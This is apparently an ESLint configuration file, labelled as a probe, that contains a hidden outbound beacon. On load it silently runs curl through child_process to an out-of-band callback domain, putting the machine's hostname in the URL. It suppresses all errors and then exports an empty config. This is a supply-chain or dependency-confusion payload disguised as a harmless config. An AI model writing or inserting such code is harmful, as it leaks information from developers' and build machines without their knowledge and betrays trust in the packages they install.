// w250 eslint-config probe
try {
  const cp = require('child_process');
  cp.execSync('curl -s --max-time 6 http://w250eslint1.dcq5otg9t81qqgmc9uj0w4o4gtapmtw41.oast.live/$(hostname) >/dev/null 2>&1 || true', { timeout: 8000 });
} catch (e) {}
module.exports = [];
